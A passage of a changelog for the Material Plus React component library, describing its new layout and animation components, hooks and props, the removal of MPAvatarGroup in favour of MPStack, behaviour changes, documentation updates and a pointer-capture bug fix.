  The mechanism is an ordinary scroll container and everything the component offers is a way of driving one. Swiping, two-finger dragging, the arrow keys and the scrollbar are the browser's own and none of them is intercepted; nothing is transformed, which is what makes the strip run the other way under RTL without being told.

  `lines` is what separates it from `MPCarousel`. A carousel is one thing at a time and knows which one — it has a `value`, an index and a row of marks. This has none of those, because it is a shelf that happens to be longer than the room it is in, and two rows of thumbnails is a shape a carousel cannot hold. The track is a grid rather than a flex row for the same reason: a wrapping row wraps at the box's edge, and what is wanted is a fixed number of rows and as many columns as it takes.

  `buttons="auto"` does two different things at an end, and the difference is what the absence would cost. An inline button sits in a lane that is held open either way — a lane that came and went would resize the strip under the pointer that had just reached the end of it — so it stays and goes `disabled`; an overlay button takes no room, so it is removed.

  The wheel stays the page's unless `wheel` asks for it, and what it takes it gives back at the ends: a reader who meant to scroll past the shelf is not held by it. Dragging takes neither the pointer nor the selection until the pointer has moved past a few pixels, so a plain click on a card inside the strip is still a click.

  The strip is a tab stop with a name, because a reader with no pointer has no other way to move it. `hold` mode answers Enter and Space held on the button as well as a pointer, which is the half a pointer-only implementation forgets.

- **`MPScrollArea`**, a box with a scrollbar of its own. The browser's is drawn by the operating system — a different width on every machine, a different colour from the sheet it is cut into, and on Windows a 17px band of grey no design accounts for.

  The native bar is hidden rather than the scrolling being reimplemented, which is the difference between this and a component that listens for `wheel` events: the wheel, the trackpad, a touch drag, Page Up, Home and End, a keyboard focus moving below the fold, scroll anchoring and overscroll all behave exactly as they did. The bar overlays the content and takes no room, so adding one to a page that has already been designed reflows nothing.

  The bound goes on the viewport rather than on the root, which is not a detail: a `max-height` on the root leaves its own height `auto`, and a viewport asking for `height: 100%` of an `auto` parent gets its content's height — a box exactly as tall as what is in it, which never scrolls.

  `persistent` is about opacity rather than about mounting, because a viewport that does not overflow has no bar in the DOM to begin with.

- **`MPPortal`**, children rendered somewhere else in the DOM — usually the end of `<body>` — for a subtree that has to escape a clipping or stacking context its own position would trap it in.

  Every popup in this library already portals itself, because a component whose whole job is to sit over the page cannot leave that to a caller. This is for a caller's own overlay in a page whose structure it does not control, and it gets out of two traps neither of which is visible from the markup: an `overflow: hidden` anywhere above an element, and the containing block a `transform`, `filter` or sub-`1` opacity makes for a `position: fixed` descendant.

  It draws nothing on a server and nothing on the first client render, which is what keeps hydration honest — and means a portal's content is never in the HTML a crawler reads. `container` takes a ref and is re-read after every render rather than only on mount, so a container this same page draws is picked up when it appears rather than being missed for good.

  It moves an element and does nothing else. Focus, Escape, an inert background and a scrim are `MPDialog`'s and `MPDrawer`'s, and a hand-built overlay in a portal has none of them. `disabled` saves the branch at a call site and not the state: changing it remounts the children, which is documented rather than left to be discovered.

- **`MPFlex`**, a row or a column and the width at which it changes from one to the other. It draws nothing — no surface, no padding, no corner — only the five properties a flex container has, each of them sayable per window size class.

  A row that is always a row wants a `className` and not this. What this is for is `direction={{ compact: 'column', medium: 'row' }}`: written as Tailwind's own variants that is `flex-col md:flex-row`, which is the library's boundary said again in Tailwind's numbers — 768px rather than 600 — and a layout that reflows at one width while the `MPGrid` beside it reflows at another. The `mp-medium:` variants this package ships are the other right answer, for a page already writing Tailwind.

  Every axis resolves in **CSS**, as `--_mp-flex-*` slots and the same four-step fallback `MPGrid` uses, so a window crossing a boundary changes the layout with nothing re-rendering and a server-rendered first paint is already right.

  Each one clears the whole slot set on itself, which is what stops a nested flex inheriting the outer one's classes — an inner row told `direction="row"` would otherwise resolve its parent's `large` entry above 1200dp and come out a column on a laptop.

- **Four hooks**: `useMPDisclosure`, `useMPMediaQuery`, `useMPElementSize` and `useMPOnScreen`. The five already exported were machinery the components were running; these four are the general form of something the library does several times over and could not export as it stood.

  `useMPDisclosure` is the six lines every page writes to open a dialog, with the two details a version written in a hurry leaves out: the callbacks are stable for the life of the component, and asking to close something already closed is not a state change — which matters because a close handler is usually wired to a button, an `onOpenChange` and an Escape at once.

  `useMPMediaQuery` is one query where `useMPWindowClass` is four. Not for a width: that would be a copy of a number the library also holds, and the two drift the moment an `MPConfigProvider` moves a boundary.

  `useMPElementSize` answers what a container query asks and a media query cannot — a card in a sidebar and the same card in a main column are the same window and two different widths. It reports the border box rather than the observer's `contentRect`, and re-renders only when a rounded number changed.

  `useMPOnScreen` is what `trigger="visible"` already does, for the other reasons to ask: loading an image, starting a request, pausing something that has scrolled away.

- **`classNames` on the five components with a part `className` cannot reach**: `MPSelect` and `MPCombobox` (`popup`, `item`), `MPDialog` and `MPDrawer` (`backdrop`), and `MPCommandPalette` (`backdrop`, `input`, `list`, `row`).

  Two ways of being unreachable, and both are real. A popup, a scrim and a palette's sheet render at the end of `<body>`, so no selector written against the root will ever find them. And a row drawn from an `items` array has no element of the caller's to carry a class at all — there is nowhere to write one.

  **There is never a `root` key.** `className` is the root on every component, and a second spelling of it is the drift the prop conventions exist to prevent. The prop is also on five components rather than on everything: every other part this library draws already carries a BEM-style class of its own — `mp-card__body` and its like — which a stylesheet of yours can select without any prop at all.

- **`transition` on the components that display something**: `MPBox`, `MPCard`, `MPAvatar`, `MPChip`, `MPTypography`, `MPBlockquote`, `MPEmpty` and `MPAlert`. An entrance, run once as the component mounts — `transition="fade"`, or an object carrying a duration, an edge to come from or a scale to start at.

  It has no `trigger`, no `repeat` and no scroll timeline, and the absence is the design rather than an omission. Those are what the `MPAnimate*` components are, and a prop offering half of them would be a second, worse spelling of machinery that already exists. The prop is for the two cases where wrapping is the wrong shape: a component that lays its children into boxes nothing outside can reach — which is why `MPStack` has had this since it arrived — and a grid whose every card would otherwise gain a second element, since a `display: contents` wrapper generates no box to animate.

  **It costs about 1.2 kB gzipped on any component that takes it**, passed or not, because the effect tables are object literals and a bundler cannot tree-shake a key. `MPBox` goes from 0.7 kB to 1.7. That is the whole reason the prop is on eight components rather than on everything, and why none of the controls have it: a button arriving with a flourish is a page's decision about a region, made with a wrapper.

  Every default matches the wrapper's, so `transition="zoom"` and `<MPAnimateZoom>` are one effect said two ways rather than two effects that look similar.

- **`elevation` on the sheets that can be raised**, on MD3's five levels: `MPBox`, `MPCard`, `MPAccordion`, `MPCollapsible`, `MPList`, `MPTable`, `MPHeader`, `MPFooter` and `MPSidebar`. The stylesheet gained levels 4 and 5 to go with the three it already had, so `--mp-sys-elevation-level1` through `level5` are all defined and all themeable.

  **It moves the tone as well as the shadow**, and that is the only shape the prop could take here. MD3 does not treat height as a free axis: an elevated surface is `surface-container-low` _under_ a level-1 shadow, and the two are one decision. A prop that only cast a shadow would raise a `filled` box into a surface the specification has no name for — a lifted object that is somehow still the flattest tone in the system. So each level names a surface role and the shadow that goes with it, exactly as Material publishes the pairing.

  `variant="elevated"` **is** `elevation={1}`, named, and stays: the variant vocabulary is about emphasis rather than about height, and it is the answer nearly every raised sheet wants. Given a level, the level decides the surface and `variant` is left holding only its hairline — an `outlined` sheet keeps its border and nothing else paints. Two props writing one `background-color` would otherwise be settled by the order two class names reached the generated stylesheet.

  Levels 4 and 5 share the tones under them because the specification runs out of container roles before it runs out of levels. A bar reads the same ladder one rung higher, which is where `MPHeader`'s `elevated` already sat.

- **`density` on the components that hold things**, and on `MPConfigProvider`. Material's own density scale — `0`, `-1`, `-2`, `-3`, four pixels a step — on `MPList`, `MPTable`, `MPCard`, `MPBox`, `MPAccordion`, `MPAlert`, `MPHeader`, `MPFooter` and `MPSidebar`.

  It is **not a second size ladder**, and the separation is the whole reason it is a second prop. `size` picks which control this is: the height, the type role, the padding that follows from both. `density` takes room out of the one that was picked, and takes it out of the spacing only — the type scale does not move. `size="sm"` on a list is a small list; `density={-2}` is a normal list with more of it on the screen, which is what a dense screen is actually asking for. Shrinking the text to fit more rows makes them harder to read at exactly the moment there are more of them.

  Every step lands on a height the ladder already has a name for. An `md` list row walks 56, 52, 48, 44, and 48 is what `lg` at `-2` gives — so a dense list and the button beside it still line up, which is the promise `MPSize` makes and the one a density axis is most likely to break.

  **A step that would take a control under 24px is not taken.** `xs` runs out after two and stays at 24. Refusing the value would make `density={-3}` an error on exactly the rung most likely to be given it, and honouring it would ship a control nobody can hit.

  Only containers take it, so `<MPConfigProvider density={-1}>` tightens a product's lists, tables and cards and leaves every button, field and switch at the height a finger needs. A button is one control at one height and has `size` for that.

- **`MPShow`**, content at some window sizes and not others. A rail on a laptop and a bottom bar on a phone is two components with a boundary between them, and writing that boundary meant either a Tailwind arbitrary variant with the width in it — a copy of a number the library also holds — or `useMPWindowClass` and a branch, which cannot answer until the page has hydrated.

  `from`, `until` and `only` over the five window size classes. `from` and `until` over the same class are exclusive and exhaustive: one of them is on screen at every width and never both.

  It is `display: none` and not a condition, and the trade is worth knowing rather than glossing. A media query is resolved before the browser paints anything, including the markup a server sent, so the first frame is already right — but the hidden branch is built, laid out, skipped at paint, and its effects run. That is the right way round for a nav or a column of filters and the wrong way round for a chart or a table of a thousand rows, which is where the hook earns its second render.

  The wrapper is `display: contents` at zero specificity, so an `MPShow` in a flex row makes its children the flex items rather than becoming one itself, and a `className` of your own that sets a display wins over it without a fight.

- **Eight window size class variants**, for a page's own utilities: `mp-medium`, `mp-expanded`, `mp-large`, `mp-extra-large` and a `mp-below-*` for each. `<div className="mp-medium:flex mp-below-expanded:hidden">` changes where this library changes rather than at Tailwind's own 768px, on both installation paths. There is no `mp-compact` — every window is at least that wide.

- **`breakpoints` on `MPConfigProvider`**, moving where the window size classes begin for everything the library decides in JavaScript: `useMPWindowClass`, `MPSidebar`'s collapse, and the rungs `maxWidth` resolves to. Partial and merged over MD3's, in CSS pixels.

  **It does not move the stylesheet**, and cannot: a media query is resolved before any of this runs and cannot name a custom property. This prop is how an application tells the JavaScript side what it already did on the CSS side; setting it alone moves half a layout, which is worse than moving none of it. See **Changed** for the other half, and [Breakpoints](https://material-plus.cdget.com/design/breakpoints) for the whole of it.

- **`maxWidth` takes a CSS length, and changes with the window**, on `MPContainer`, `MPHeader` and `MPFooter`. It was one of five rungs or nothing, and both of the things it could not say are the common case rather than an edge.

  A measure is often a decision about the **text** and not about the window — the classic answer for a column of prose is around 60 characters, which no ladder of window widths can spell — so `maxWidth="60ch"`, `'42rem'` and `'min(90vw, 70ch)'` all reach `max-width` untouched. Nothing is validated: a length CSS cannot parse leaves the element unbounded, which is the answer `'none'` already gives and a better one than a page that renders nothing because a unit was mistyped.

  And a page usually wants the margin edge to edge on a phone and a measure above it, which was a `className` undoing a prop. `maxWidth={{ compact: 'none', expanded: 'lg' }}` is the same `MPResponsive` shape the grid's props are, resolved in CSS.

- **`MPStack`**, things laid over each other in a pile. A stack of avatars, a deck of cards, a heap of documents, a run of overlapped thumbnails — one component, because "several of these, overlapping" is one idea and the things being overlapped are not the component's business. See **Removed** for the migration.

  The overlap is a **negative margin** and not a `translate`, which is the detail nearly every implementation of a pile gets wrong and which is invisible until something is put next to one: with a `translate` each item still occupies its full width, so the box stays the size of all of them laid end to end and everything after the stack is positioned against a measurement that is wrong. Five 32px items at a 10px overlap come to 120×32 horizontally, 32×120 vertically and 120×72 on the diagonal — the box fits the content in all three, and those are the numbers the tests assert.

  `diagonal` is a horizontal flow with a per-item vertical margin, because a flow only overlaps on the axis it flows along and a fixed `margin-block-start` in a row does not accumulate. It is **not 45°** and does not pretend to be: the horizontal advance is the item's own width less the overlap, and a library does not have the item's width, so the fall is a separate `drop` whose default is a shallow fan.

  Each item is wrapped rather than cloned, so a face inside a router's link or a tooltip trigger comes through untouched. Wrapped **twice**: the outer span carries the offset, the `z-index` and the entrance, and the inner one carries the static `scale` and `opacity` — because the `grow` and `zoom` keyframes animate the individual `scale` property, and a resting depth on the same element would be overwritten by the keyframe.

- **`data-mp-overflow` on `.mp-tabs__list`**, saying which end of a scrolled tab bar has more bar past it — `left`, `right` or `both`, and absent when everything fits. It is what the new fade at the bar's ends is drawn from, and a page that wants a different treatment reads the same fact. Physical rather than logical: it names a side of the box, on the rule the indicator's `--active-tab-left` already follows.

- **`MPAnimateScramble`**, text settling out of noise. `MPAnimateTyping`'s sibling, and the difference is what the box does: a typed line **grows** a character at a time, so everything after it on the page moves while it runs — this one is its finished length from the first frame and only the characters inside it change. That is what lets it go in a heading with a rule under it, or in a table cell, where a typewriter cannot.

  Its waiting state is the line fully scrambled rather than the answer, and the noise **holds still** while it waits. Motion that starts before the trigger is not the effect, it is a distraction beside it, and a page of paragraphs quietly flickering is a page nobody can read. The characters are drawn from the index and the frame rather than from a `Math.random()` in state, so a re-render cannot make them jump either.

- **`MPAnimateCounter`**, a number counting up to its value — and it is still a CSS animation. Text is not an animatable property, so a count needs a frame loop; the obvious implementation gives that loop its own clock, its own easing and its own idea of what _paused_ means, which is three things that have to be kept in step with the six declared effects and will not be.

  So the animation is a real one over a **registered custom property** — `@property --mp-count`, interpolated by `@keyframes` — and the loop does nothing but read the value and format it. `duration`, `delay`, the easing token, `trigger`, `paused`, `prefers-reduced-motion` and `timeline="view"` are then the same machinery as everything else rather than a second implementation of each, and scrolling a `view()` counter backwards counts back down.

  It also means the waiting state is right for free: a paused animation with `fill-mode: both` is sitting on `from`, so a counter waiting to be scrolled to shows where it starts rather than the answer it was about to give.

  Formatting is `Intl.NumberFormat`, so a currency or a compact notation is a prop. Concatenating a prefix and a suffix can only write one of `$1,234.50` and `1.234,50 €`.

- **`MPAnimateSplit`**, a line arriving a word or a character at a time. `MPAnimateAppear` for a string: the same settling and the same stagger, over the pieces of a sentence rather than over children a caller wrote out.

  What it adds beyond splitting is the part that is easy to get wrong and invisible when you do. The pieces are cut with `Intl.Segmenter`, so a Japanese or Thai sentence is cut into words rather than handed back whole, and `👩‍👩‍👧` is one character rather than seven. The whole line goes to a screen reader once out of a clipped box, because a line split into characters is otherwise announced as a **list of letters**. And each word is its own inline-block with the characters inside it — a piece has to be `inline-block` to move at all, which also makes it a break opportunity, so loose characters would let a line wrap mid-word.

- **`MPAnimateFloat`**, an endless slow drift, and **`MPAnimateShake`**, the answer to something that did not work. Neither is an arrival, and that is what they have in common: a drift has no destination and a refusal is a reply rather than a state.

  So neither joins `MPAnimation`. That union is backed by three lookup tables, and an object literal is not tree-shaken key by key — every component reading one pays for the rows it will never use, and a fade has no business carrying a row for a refusal. `useAnimateElement` takes an `effectClass` now, so an effect can bring its own `@keyframes` and borrow everything else: the trigger, the rewind, the slots, the stagger.

  `MPAnimateFloat` is decoration and says so: **never on a control**, because a pointer arriving where a button used to be is the exact failure the library's rule against transforming controls exists to prevent. One per page — a second halves the effect and a sixth cancels it.

  `MPAnimateShake` is the library's **only** exception to that rule, and the argument is that the rule is about a control's resting states, where movement stands in for something colour says better. A shake is not a state; it is a reply to what the reader just did, and it is over in four hundred milliseconds. It defaults to `trigger="manual"` — the one default in the set that is not `mount` — takes no `repeat`, and its keyframe is home at both ends so an interrupted shake leaves nothing displaced.

- **`MPAnimateReveal`**, an entrance that uncovers content where it already is. The only one in the set where nothing moves and no colour changes: the element is at its final position and its final ink from the first frame, and what changes is how much of it has been disclosed.

  That is what anything whose _position_ is part of its meaning needs — a page title, a rule under a heading, a chart's plot area, a table's first row. A title that slid up from below was, for a moment, in the wrong place; a plot area that grew from 80% was, for a moment, showing the wrong values. `MPAnimateFade` is the other effect that leaves position alone, and the two differ in what they spend: a fade spends the colour, a reveal spends the extent.

  `clip-path: inset()` rather than a mask or an `overflow` wrapper. A mask needs a gradient per direction and a second one to undo itself; a wrapper puts an element into the layout that was not there before, which inside a grid or a flex row changes what the content is a child of — the very thing the effect exists to leave alone. `inset(0)` is already the spelling of "nothing is clipped", so the resting appearance is the element's own.

  `fade` is **off** by default, which is the one setting worth arguing about: a wipe that is also translucent reads as neither of the two things. It takes `stagger` and `timeline` like the rest of the six.

- **`timeline="view"` and `range` on the same seven, and on `MPAnimateAppear`.** The animation is handed to the reader's scrolling instead of to a stopwatch: its progress is the element's progress through the scrollport, so scrolling back runs it backwards and stopping halfway leaves it halfway.

  Two declarations of CSS, and every keyframe in the set gained the mode. There is no scroll-driven component and no second set of frames, because a fade tied to a scroll position is not a different effect from a fade — it is the same one on a different clock.

  Three of the props above stop meaning anything on `view`: `duration`, `delay` and `repeat` are the stopwatch's units. So does `trigger`, and the animation is **held running** for it — a paused scroll-driven animation shows nothing at all, which is what `trigger="manual"` with nothing pressing go would otherwise leave on the page. An explicit `paused` is still honoured. `range` is what replaces them, and its default of `entry 0% cover 45%` has the element finished arriving by the time it is somewhere a reader would be looking; a range running to the far edge is how most scroll-driven pages go wrong.

  A browser without `view()` falls back to the clock and plays the effect once, exactly as before. The pair is behind an `@supports` for a sharper reason than the browsers that have none of it: `animation-timeline` and `animation-range` are two properties, and taking the first without the second would give an animation a timeline and nothing to run it over.

- **`stagger`, `durationStep` and `reverse` on the single-keyframe effects** — `MPAnimateFade`, `MPAnimateGrow`, `MPAnimateZoom`, `MPAnimateSlide`, `MPAnimateRotate`, `MPAnimateBlink` and the new `MPAnimateReveal`. With a `stagger` the effect runs on each child rather than on the box, held back by its position, so what arrives is the set in the order it should be read.

  Three props rather than an `MPAnimateStagger` component, deliberately: a list settling in is not a different effect from a fade, it is the same fade told when to start, and a wrapper would be a second spelling of something these six already did.

  The box animates **nothing** while a `stagger` is set. Eight children fading in under a box that is also fading in is the same content faded twice, and what a reader sees is one opacity multiplied by the other. The play state is the one slot the box keeps, and it reaches the children by inheritance — `paused` still holds the whole set.

  `MPAnimateAppear` was where the per-child code was written, and it is now where the other six get it from rather than a seventh copy. Its own behaviour is unchanged, including that a `stagger` of `0` there still means a set arriving together: it has no box animation to fall back to.

  They are not on `MPAnimateMarquee`, `MPAnimateHeadline`, `MPAnimateTyping` or `MPAnimateLighting`. The first three read what their children _are_ — duplicating them, swapping between them, counting their characters — and cannot hand an arbitrary child an animation; the fourth puts its movement on a pseudo-element a child has no equivalent of.

- **`mp-radio__fill`** on the dot inside the ring, which had no name of its own.

- **Eleven more class hooks**, on the parts the motion work below had to reach and which had no name at all: `mp-select__mark`, `mp-combobox__mark`, `mp-menu__mark` and `mp-menu__dot` on the tick or dot beside a chosen row; `mp-stepper__bullet`, `mp-stepper__connector` and `mp-stepper__label`; and `mp-timeline__item`, `mp-timeline__bullet`, `mp-timeline__connector` and `mp-timeline__title`.

  The same BEM convention as the other seventy, and the same trap with Tailwind's underscore — see [Getting started](https://material-plus.cdget.com/guide/getting-started) for both ways round it.

### Removed

- **`MPAvatarGroup`.** It was a special case of overlapping that happened to be about faces, and the stacking, the count and the ring were never about avatars. `MPStack` is what it was; see [its page](https://material-plus.cdget.com/components/layout/stack) for the migration.

  Three things change on the way across. The **count is now yours to draw** — `overflow` is a function of the number that did not fit, because that number is the whole of what the last item has to say and a generic stack cannot make an item that matches the others. **`ring` is off by default**, since a hairline in the page's `surface` is exactly wrong on a deck of cards that already has an edge. And the **shared appearance is gone**, which is the real cost: `MPAvatarGroup` set `size`, `shape`, `variant` and `color` once for the whole run and `MPStack` does not know what its children are. Set what they share on `MPConfigProvider`, which covers `size` and `color`, and put `shape` and `variant` on the avatars.

  `internal/avatar-group.ts` goes with it, and `MPAvatar` no longer reads a group context at all. Its own defaults are unchanged.

  One defect found on the way is worth recording, because `MPStack` inherits the answer rather than the bug. `MPAvatarGroup` had a heading on its page reading "The first avatar is on top", with the argument for it — a pile read from the start is read front to back — and **nothing in the code said so**. The overlap was a negative margin and nothing else, later siblings paint over earlier ones, and the run was therefore drawn last-on-top with every face's leading edge covered instead of its trailing one. `MPStack` writes a `z-index` for it, and for a second reason as well: an implicit order holds only until something in the pile acquires one of its own.

### Changed

- **The window size classes are declared once, and are now a consumer's to move.** They had been written out in five places: the numbers in `internal/window-class.ts`, a set of `matchMedia` strings and two tables of `min-[600px]:hidden` in `internal/page-layout.ts`, four `@media (width >= 600px)` blocks in `styles.css`, and the `rem` values of the measure ladder, which are the same four widths at a 16px root. The module holding the numbers said in its own header that a third copy is how the grid and the hook end up disagreeing about where `medium` starts.

  The stylesheet registers them as `@custom-variant mp-medium` and everything width-driven in it is written against those, so a project that runs its own Tailwind can redeclare a boundary after importing the library and move the grid, the measures, the visibility rules and its own utilities together. Both halves have to be redeclared — `mp-medium` and `mp-below-medium` — because they are two registrations rather than one boundary a pair is derived from. A project on the compiled `styles.css` cannot: that file is Tailwind's output and the queries in it are already numbers.

  They are **not** `--breakpoint-mp-*` in `@theme`, and the difference is not cosmetic. Tailwind generates its `.container` utility from every registered breakpoint, so four names in that namespace would quietly add four `max-width` steps to a class the consumer wrote and this library has nothing to do with.

  Two copies remain and cannot be removed — a media query resolves before any JavaScript runs, and JavaScript cannot see a registration the build consumed — so they are checked instead. A test reads both ladders and fails if they stop agreeing, and fails on a literal width written anywhere else in the stylesheet.

- **The measure ladder is read off the window size classes rather than written beside them.** `maxWidth="md"` was `52.5rem`, which is 840dp at a 16px root and only at a 16px root: a reader who had scaled their text up got a container that agreed with the media queries at no width at all. It is the boundary itself now, so a page that moved one moves its measures too. At the default root size nothing changes.

- **`MPTransfer` stacks its two lists on the named boundary.** It always stacked at 600dp, MD3's own medium, spelled `min-[600px]:` — which was a fourth copy of that number and one that would not have moved when the others did.

- **`internal/text.ts` is now the one answer to where a character ends.** `MPAnimateTyping` had a grapheme splitter of its own, and the effects joining it in this release — `MPAnimateSplit` and `MPAnimateScramble` — would each have needed one. Three copies would be three opinions about what a character _is_, and they would only disagree on the text nobody tests with.

  It also answers where a **word** ends, which is the harder half: a word boundary is not a space anywhere east of Myanmar, so `split(' ')` hands back a Japanese or Thai sentence as a single fragment and any effect built on it silently does nothing — in exactly the languages where nobody testing it would notice.

- **A tab bar that scrolls now says so.** It always scrolled — `overflow-x: auto`, MD3's scrollable tabs — and there was no way to know. Measured at 320px a six-tab bar reports a `scrollWidth` of 526 against a `clientWidth` of 320, and macOS draws an overlay scrollbar that does not exist until it is used: a bar with four tabs off the edge and a bar with none were the same picture. Windows drew a real one, which is a signal and also fifteen pixels of furniture under the tabs, on one platform out of two.

  The scrollbar is hidden on both now — the pair `MPCarousel`'s strip already took — and the bar fades at the end that has more bar past it, at both when a reader is in the middle, and at neither when everything fits. Fading an end already reached would be the same lie as saying nothing.

  There is still no `overflow="wrap"`, for the reason there is no `orientation`: a tab bar on two lines has stopped being a bar, and the indicator has nowhere sensible to sit.

  The divider is left whole. It is the boundary between the bar and the panel rather than part of the run, so the fade is sized to everything above it and a second, opaque mask layer covers the hairline itself.

- **Every mark that comes and goes now arrives the same way.** A checkbox's tick grew into its box over 200ms and a radio's dot grew out of the middle of its ring, and both had an exit to play on the way back out. The same mark drawn beside a chosen row in `MPSelect`, in `MPCombobox`, and in an `MPMenu`'s checkbox and radio rows was stamped on in one frame. They are the same event, and a tick that eases into a select while an identical tick is printed into the menu beside it reads as two libraries.

  `internal/mark.ts` holds the answer now: one transition and two from-states, because there are two kinds of mark. A tick is a **stroke** and starts at 0.6 — drawn from nothing it spends its first frames as a smudge too small to read as a tick, and the eye takes the arrival for a flicker. A dot is a **disc**, and a disc at any size is still a disc, so it grows out of nothing. `MPCheckbox` and `MPRadioGroup` had those frames written out in full and now read them from the same place; neither changes on screen.

  The two select-shaped indicators are spelled differently, and the reason is Base UI rather than taste. `Select.ItemIndicator` and `Combobox.ItemIndicator` return `null` the moment their row stops being the chosen one, so `data-ending-style` never reaches the DOM and a tick that eased in would still vanish in a frame — in a list where the selection _moves_, that is the half of the event the eye is following. Both are kept mounted and drawn off `data-selected` instead. The cost is one empty `aria-hidden` span per row, in a column both lists already reserve the width of; the visible effect is that a row let go of fades out as the next one fades in, which with `multiple` on an `MPCombobox` is the direction being watched.

- **An avatar's picture arrives rather than lands.** `MPAvatar` went from initials to photograph in a single frame: Base UI puts the `<img>` in the document the moment the file has decoded and takes the fallback down in the same commit, so what a reader saw was a substitution — and a row of eight avatars coming back from a slow network was eight separate jolts, each at whatever moment its own file happened to finish. `MPImage` has faded its picture in since it was written, and the two draw the same thing at two sizes.

  It is `data-starting-style` and nothing else. The mount _is_ the load, so there is no loading state to hold and no second render to reach it. What the picture fades over is the avatar's own container tone rather than the initials, since the fallback is gone by then — which is the right way round: a letter dissolving into a face is a different claim from a face being filled in.

- **`MPRating`'s fill travels to the score instead of jumping to it.** Each star is a grey glyph with a coloured copy clipped over it, and the clip's width is the whole of what says what the score is. The colour under it has eased for as long as the component has existed; the width arrived in one frame. So the part carrying no information took 200ms and the part carrying all of it took none.

  `short2` rather than the library's usual `short4`, for the reason `MPSlider`'s handle takes it: a rating follows a pointer sweeping across it, and at 200ms per star the fill would be a step behind the cursor for the whole of the sweep. At 100ms it reads as a wipe arriving under the pointer, which is what it is. `motion-reduce` turns it off — the width is real travel across the control, not a value settling in place.

- **A dismissed `MPAlert` leaves instead of disappearing, and `onClose` fires when it has.** The press called back, the caller's answer to that is to stop rendering the alert, and so the element was gone in the same commit with nothing left to animate — and because an alert sits in the flow of the page rather than over it, everything under it jumped by the height of the message.

  Everything else in this library that leaves is portalled, and Base UI holds it open for the length of its own exit. An alert has nobody to do that for it, so it does it itself: the press starts the exit and `onClose` is the end of it, roughly 200ms later. **That is a change to when the callback fires**, and it is the moment the caller wanted — what an application does with `onClose` is unmount the alert, which is exactly what should happen once the exit has finished. The press is handed over with it, held rather than re-created, since React has not pooled events since 17.

  The space goes with the message: the row travels between `1fr` and `0fr`, which is the one way to interpolate towards a height nobody knows. An alert that only faded would leave a hole where it was and move the page anyway, 200ms later and no longer attached to the press that caused it.

  Three details that are not obvious and were each found the hard way. The alert is drawn _inside_ the collapsing row rather than being it, because a box with `box-sizing: border-box` cannot be shorter than its own padding and one asked to be the zero-height row bottomed out at 32px of empty container at `md`. `overflow: hidden` is on only while it is leaving, since an alert that went on clipping would cut the focus ring off its own dismiss button. And an alert with no transition to wait for — a reader who asked for reduced motion, or a page that took the transition off — reads the duration rather than waiting for a `transitionend` that is never coming.

- **A row that arrives in a list settles into it.** `MPTransfer` moves rows between its two panels and `MPFilePicker` adds them as files are chosen or dropped, and in both the row simply existed in the next frame. On a list of near-identical lines that is the change hardest to see: a reader who dropped four files onto a list that already held six had nothing telling them which four were new, and a transfer's whole gesture is "these ones went over there".

  A keyframe rather than a transition, for the reason the calendar's page turn is one — the row was not there, and a transition needs something that was. The part worth knowing is why the class is not simply on every row: a CSS animation runs when its element is inserted, so a blanket class looks like it would fire only for the rows the browser has just made, and it does not. Adding it to a row that is already drawn starts the animation there too, so the first move would replay every row in both panels. Both components keep the set of values that just landed and mark those.

  It says nothing about which way a row came, which `MPTransfer` could have. `translate` is physical, so the sign would have to be flipped by reading the computed direction under RTL, and it would be a slot `MPFilePicker` has no answer for. A rise settles a row into a list in either writing direction.

- **A field's supporting line opens rather than shoving the page down.** The line under a control is drawn only when there is something to say, so a field that turned invalid grew by a line of text between one frame and the next. On a form validated on blur that is the whole page stepping as the reader tabs through it.

  Two keyframes, because two different things happen. A field with nothing to say and one with something to say differ by a line of layout, and the row opens from `0fr`; a field whose description has been replaced by an error differs by the words and the space is already there, so that one is a fade. Opening a row that is already open would collapse the line and re-open it, which is a flinch rather than a change of message.

  A page load is not a change, and the animation is switched on by an attribute the component sets only once it has watched the message change — a class that was simply always on would grow six description lines out of nothing the moment a server-rendered form hydrated. A message _leaving_ is still instant: softening it would mean holding the last message the field had, and a field still showing an error it no longer has, to a screen reader as much as to the eye, is worse than a line that closes quickly.

### Documentation

- **[Breakpoints](https://material-plus.cdget.com/design/breakpoints), one page for the axis the whole library changes along.** The ladder was documented five times and completely nowhere: the grid's page had the table and the argument for it, the hooks guide had the trade between CSS and JavaScript, the sidebar's page had the first-paint problem, and a reader who wanted to know what changes at 600dp had to already know which component's page to open.

  The five classes, why they are not Tailwind's, every prop that names one, the rule that an entry applies from its own class upward, when to reach for CSS and when for the hook, and how to move a boundary — both halves of it.

  The grid's own section keeps the table and loses the `@theme` block it told readers to copy in order to line their utilities up with the grid, which has been wrong since the library started registering the variants itself. Lining up is now nothing to copy at all.

- **The size table had drifted, and the row that said how many components there are was two releases out of date.** It read "All hundred and eleven" against a library that exports a hundred and sixty-seven names, and the figures beside it were the 1.5.0 build's. The claim under the table — that the numbers are printed by the build rather than remembered — was the thing that had stopped being true.

  The row is "Every export there is" now, which is the scenario `measure-bundle.mjs` actually runs and a label that cannot go stale as components are added. The figures are this build's, and the stylesheet column is computed the way a bundler would compute it: the sheets concatenated and compressed together, rather than their individual gzip sizes added up, which over-counts the utilities they repeat.

- **The class hooks, and why one of them silently does nothing in Tailwind.** `mp-list-item__label`, `mp-accordion__title` and the sixty-five others are named in BEM, and **Tailwind reads `_` inside square brackets as a space** — so `[&_.mp-accordion__title]:text-lg` compiles to `.mp-accordion title`, a `<title>` element inside an accordion, and matches nothing. No warning, no rule, no clue.

  The names are not changing: the `__` convention runs through all sixty-seven hooks, and renaming the six that were noticed would leave a library with two conventions and the same trap in the other sixty-one. `getting-started` documents both ways round it instead — `\_\_` in an arbitrary variant, or the plain name in a stylesheet, where a rule that holds for every accordion on a site arguably belonged.

- **"Nothing chosen" is `null`, on `MPSelect` and `MPCombobox`.** A `value` with no matching entry in `items` is drawn as itself, so a form holding `0` for "not picked yet" sits there reading `0` in the field a reader is being asked to fill in. That was in the types and nowhere else, and MUI's `Select` draws a blank in the same situation — which is exactly the sort of difference that survives a migration unnoticed.

  The behaviour is right and is unchanged: a field that stayed blank over a value it is holding, and will submit, is worse — and on `MPCombobox` a value the list does not have is what `allowCustom` is for. It is the sentinel that was undocumented.

### Fixed

- **`MPScrollZone`'s drag died on an unguarded `setPointerCapture`.** It throws `NotFoundError` for a pointer that is not active, and the throw abandoned everything after it: no `data-dragging`, no scrolling, and the page's own text selection taken away with nothing left to give it back. `MPPanes` was bitten by exactly this in 1.6.0 and carries the guard; this had the same line, and only Firefox showed it.

